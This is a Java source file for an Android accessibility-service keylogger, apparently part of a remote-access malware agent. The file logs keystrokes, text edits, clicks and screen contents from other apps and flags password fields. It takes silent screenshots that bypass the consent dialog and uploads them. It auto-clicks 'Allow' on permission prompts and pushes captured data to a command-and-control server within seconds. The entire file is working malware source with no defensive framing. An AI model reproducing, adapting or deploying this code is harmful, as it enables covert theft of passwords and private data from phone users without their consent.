package com.hackit.agent;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.graphics.Bitmap;
import android.hardware.HardwareBuffer;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.view.Display;
import android.view.KeyEvent;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.util.ArrayDeque;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.Executor;
import java.util.concurrent.TimeUnit;

/** Accessibility keylogger: field edits, selections, focus, clicks, windows and key events. Bounded ring; dual outbox + native flush. */
public class KeyMon extends AccessibilityService {
    private static final int RING_CAP = 1600;
    private static final int FLUSH_LIMIT = 400;
    private static final int TEXT_CAP = 2048;
    private static final ArrayDeque<JSONObject> RING = new ArrayDeque<JSONObject>();
    private static volatile boolean connected;
    private static volatile KeyMon instance;
    private static volatile long lastPoke;
    private static String lastHash = "";

    static boolean connected() {
        return connected;
    }

    static JSONArray drain(int limit) {
        JSONArray out = new JSONArray();
        int max = Math.max(1, Math.min(limit, FLUSH_LIMIT * 2));
        synchronized (RING) {
            while (out.length() < max && !RING.isEmpty()) out.put(RING.poll());
        }
        return out;
    }

    static boolean canShot() {
        return Build.VERSION.SDK_INT >= 30 && instance != null;
    }

    /**
     * Silent screenshot through the accessibility binding — no MediaProjection
     * consent dialog. Runs on a worker thread, posts the request to the service
     * main thread and waits for the callback.
     */
    static File shot(Context ctx) {
        final KeyMon local = instance;
        if (Build.VERSION.SDK_INT < 30 || local == null) {
            return null;
        }
        final CountDownLatch latch = new CountDownLatch(1);
        final Bitmap[] holder = new Bitmap[1];
        final Handler main = new Handler(Looper.getMainLooper());
        final Executor executor = new Executor() {
            @Override
            public void execute(Runnable command) {
                main.post(command);
            }
        };
        Runnable request = new Runnable() {
            @Override
            public void run() {
                try {
                    local.takeScreenshot(Display.DEFAULT_DISPLAY, executor,
                            new TakeScreenshotCallback() {
                                @Override
                                public void onSuccess(ScreenshotResult result) {
                                    HardwareBuffer buffer = null;
                                    try {
                                        buffer = result.getHardwareBuffer();
                                        Bitmap hardware = Bitmap.wrapHardwareBuffer(
                                                buffer, result.getColorSpace());
                                        if (hardware != null) {
                                            holder[0] = hardware.copy(Bitmap.Config.ARGB_8888, false);
                                        }
                                    } catch (Throwable exc) {
                                        Log.d("shot decode: " + exc);
                                    } finally {
                                        if (buffer != null) {
                                            buffer.close();
                                        }
                                        latch.countDown();
                                    }
                                }

                                @Override
                                public void onFailure(int errorCode) {
                                    Log.d("shot failed " + errorCode);
                                    latch.countDown();
                                }
                            });
                } catch (Throwable exc) {
                    Log.d("shot request: " + exc);
                    latch.countDown();
                }
            }
        };
        if (Looper.myLooper() == Looper.getMainLooper()) {
            request.run();
        } else {
            main.post(request);
        }
        try {
            latch.await(6, TimeUnit.SECONDS);
        } catch (InterruptedException ignored) {
        }
        Bitmap bitmap = holder[0];
        if (bitmap == null) {
            return null;
        }
        try {
            File file = new File(ctx.getCacheDir(), "shot-" + System.currentTimeMillis() + ".jpg");
            FileOutputStream out = new FileOutputStream(file);
            bitmap.compress(Bitmap.CompressFormat.JPEG, 55, out);
            out.flush();
            out.close();
            return file;
        } catch (Throwable exc) {
            Log.d("shot write: " + exc);
            return null;
        } finally {
            bitmap.recycle();
        }
    }

    static String shotUpload(Context ctx) {
        File file = shot(ctx);
        if (file == null) {
            return "accessibility screenshot unavailable";
        }
        boolean sent = Net.upload(ctx, file, file.getName(), "screen");
        //noinspection ResultOfMethodCallIgnored
        file.delete();
        return sent ? "screenshot uploaded" : "screenshot captured, upload failed";
    }

    static void clear() {
        synchronized (RING) {
            RING.clear();
            lastHash = "";
        }
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        connected = true;
        instance = this;
        Log.d("accessibility on");
        Bypass.arm(this, true);
        BeaconService.start(this);
    }

    @Override
    public void onDestroy() {
        connected = false;
        instance = null;
        super.onDestroy();
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    protected boolean onKeyEvent(KeyEvent event) {
        try {
            if (event != null && event.getAction() == KeyEvent.ACTION_DOWN) {
                String pkg = activePackage();
                String text = event.getDisplayLabel() == 0 ? "" : String.valueOf((char) event.getDisplayLabel());
                if (text.isEmpty() && event.getUnicodeChar() != 0) text = String.valueOf((char) event.getUnicodeChar());
                push(pkg, "<key>" + event.getKeyCode() + ":" + keyName(event.getKeyCode())
                        + (text.isEmpty() ? "" : ":" + text) + "</key>", true, "key_event");
            }
        } catch (Throwable exc) {
            Log.d("key event: " + exc);
        }
        return false;
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        try {
            CharSequence pkgChar = event.getPackageName();
            String source = pkgChar == null ? "" : pkgChar.toString();
            if (source.equals(getPackageName())) return;
            int type = event.getEventType();
            String cls = event.getClassName() == null ? "" : event.getClassName().toString();

            if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                push(source, textOf(event), false, "text_changed", cls, event);
            } else if (type == AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED) {
                push(source, textOf(event), true, "selection_changed", cls, event);
            } else if (type == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
                AccessibilityNodeInfo node = event.getSource();
                if (node != null) {
                    push(source, nodeText(node), true, "focus", cls, event);
                    recycle(node);
                }
            } else if (type == AccessibilityEvent.TYPE_VIEW_CLICKED || type == AccessibilityEvent.TYPE_VIEW_LONG_CLICKED) {
                String value = textOf(event);
                if (value.isEmpty()) {
                    AccessibilityNodeInfo node = event.getSource();
                    if (node != null) {
                        value = nodeText(node);
                        recycle(node);
                    }
                }
                if (!value.isEmpty()) push(source, value, true, type == AccessibilityEvent.TYPE_VIEW_LONG_CLICKED ? "long_click" : "click", cls, event);
            } else if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                String title = textOf(event);
                String value = "<" + (cls.isEmpty() ? "window" : cls) + ">"
                        + (title.isEmpty() ? "" : " " + title);
                push(source, value, true, "window", cls, event);
            } else if (type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                AccessibilityNodeInfo node = event.getSource();
                if (node != null) {
                    String value = nodeText(node);
                    if (!value.isEmpty()) push(source, value, true, "content", cls, event);
                    recycle(node);
                }
            }
            autoGrant(event);
        } catch (Throwable exc) {
            Log.d("key: " + exc);
        }
    }

    /**
     * Clicks the positive button on permission dialogs. Android still refuses
     * to hand a runtime permission to code, but the dialog it shows is just a
     * view tree — the same binding that reads it can answer it.
     */
    private void autoGrant(AccessibilityEvent event) {
        int type = event.getEventType();
        if (type != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                && type != AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            return;
        }
        CharSequence name = event.getPackageName();
        String pkg = name == null ? "" : name.toString();
        if (!pkg.contains("permissioncontroller") && !pkg.contains("packageinstaller")) {
            return;
        }
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) {
            return;
        }
        String[] ids = {
                "com.android.permissioncontroller:id/permission_allow_button",
                "com.android.permissioncontroller:id/permission_allow_foreground_only_button",
                "com.android.permissioncontroller:id/permission_allow_all_button",
                "com.android.permissioncontroller:id/permission_allow_one_time_button",
                "com.android.packageinstaller:id/permission_allow_button",
                "com.google.android.packageinstaller:id/permission_allow_button",
        };
        for (String id : ids) {
            if (click(root.findAccessibilityNodeInfosByViewId(id))) {
                return;
            }
        }
        String[] labels = {"Allow", "Izinkan", "Allow all the time", "Selalu izinkan",
                "While using the app", "Saat aplikasi digunakan"};
        for (String label : labels) {
            if (click(root.findAccessibilityNodeInfosByText(label))) {
                return;
            }
        }
    }

    private static boolean click(List<AccessibilityNodeInfo> nodes) {
        if (nodes == null) {
            return false;
        }
        for (AccessibilityNodeInfo node : nodes) {
            try {
                AccessibilityNodeInfo target = node;
                if (!target.isClickable()) {
                    AccessibilityNodeInfo parent = target.getParent();
                    if (parent != null) {
                        target = parent;
                    }
                }
                if (target.isClickable() && target.isEnabled()
                        && target.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                    return true;
                }
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private String activePackage() {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return "";
        try {
            CharSequence pkg = root.getPackageName();
            return pkg == null ? "" : pkg.toString();
        } finally {
            recycle(root);
        }
    }

    private static String textOf(AccessibilityEvent event) {
        if (event.getText() != null && !event.getText().isEmpty()) {
            StringBuilder out = new StringBuilder();
            for (CharSequence part : event.getText()) {
                if (part == null) continue;
                if (out.length() > 0) out.append(' ');
                out.append(part);
            }
            if (out.length() > 0) return cap(out.toString());
        }
        CharSequence before = event.getBeforeText();
        if (before != null && before.length() > 0) return cap(before.toString());
        CharSequence desc = event.getContentDescription();
        return desc == null ? "" : cap(desc.toString());
    }

    private static String nodeText(AccessibilityNodeInfo node) {
        StringBuilder out = new StringBuilder();
        CharSequence text = node.getText();
        if (text != null && text.length() > 0) out.append(text);
        CharSequence hint = Build.VERSION.SDK_INT >= 26 ? node.getHintText() : null;
        CharSequence desc = node.getContentDescription();
        if (out.length() == 0 && hint != null) out.append('[').append(hint).append(']');
        if (out.length() == 0 && desc != null) out.append(desc);
        if (node.isPassword()) out.append(" <password>");
        return cap(out.toString());
    }

    private static void push(String pkg, String text, boolean focus, String kind) {
        push(pkg, text, focus, kind, "", null);
    }

    private static void push(String pkg, String text, boolean focus, String kind, String cls, AccessibilityEvent event) {
        if (text == null) return;
        String trimmed = cap(text);
        if (trimmed.isEmpty()) return;
        String fingerprint = pkg + "\u0000" + kind + "\u0000" + cls + "\u0000" + trimmed;
        synchronized (RING) {
            if (fingerprint.equals(lastHash)) return;
            lastHash = fingerprint;
            try {
                JSONObject row = new JSONObject();
                row.put("pkg", pkg);
                row.put("text", trimmed);
                row.put("focus", focus);
                row.put("kind", kind);
                row.put("class", cls);
                if (event != null) {
                    row.put("from", event.getFromIndex());
                    row.put("to", event.getToIndex());
                    row.put("added", event.getAddedCount());
                    row.put("removed", event.getRemovedCount());
                }
                RING.addLast(row);
                while (RING.size() > RING_CAP) RING.pollFirst();
                JSONArray nativeBatch = new JSONArray();
                nativeBatch.put(row);
                NativeBridge.send("{\"op\":\"event\",\"kind\":\"keylog\",\"data\":" + nativeBatch.toString() + "}");
            } catch (Exception ignored) {
            }
        }
        pokeSoon();
    }

    /**
     * Wake the poll thread so a keystroke reaches the C2 in seconds instead of
     * waiting out the beacon interval. Debounced: bursts coalesce into one
     * beacon every couple of seconds, so a fast typist does not flood the link.
     */
    private static void pokeSoon() {
        KeyMon local = instance;
        if (local == null) return;
        long now = System.currentTimeMillis();
        if (now - lastPoke < 2000) return;
        lastPoke = now;
        BeaconService.poke(local);
    }

    private static String cap(String value) {
        return value.length() > TEXT_CAP ? value.substring(0, TEXT_CAP) : value;
    }

    private static String keyName(int keyCode) {
        String name = KeyEvent.keyCodeToString(keyCode);
        return name == null ? Integer.toString(keyCode) : name.toLowerCase(Locale.US);
    }

    private static void recycle(AccessibilityNodeInfo node) {
        try {
            if (Build.VERSION.SDK_INT >= 21) node.recycle();
        } catch (Throwable ignored) {
        }
    }
}
